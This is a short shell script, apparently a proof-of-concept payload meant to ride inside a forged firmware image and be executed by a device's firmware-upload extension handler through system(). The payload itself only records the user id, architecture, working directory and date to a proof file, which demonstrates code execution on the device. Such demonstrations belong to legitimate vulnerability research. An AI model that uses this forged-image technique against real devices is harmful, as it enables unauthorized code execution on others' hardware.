#!/bin/sh
# payload carried inside the forged firmware image (extension entry /tmp/poc.sh, exec=1)
# Written to /tmp and executed by upload_firmware's extension-file handler: system("%s/%s")
echo "poc: $(busybox id), argv0=$0" > /ev/poc_proof.txt
echo "poc: $(uname -m), cwd=$(pwd), date=$(date)" >> /ev/poc_proof.txt
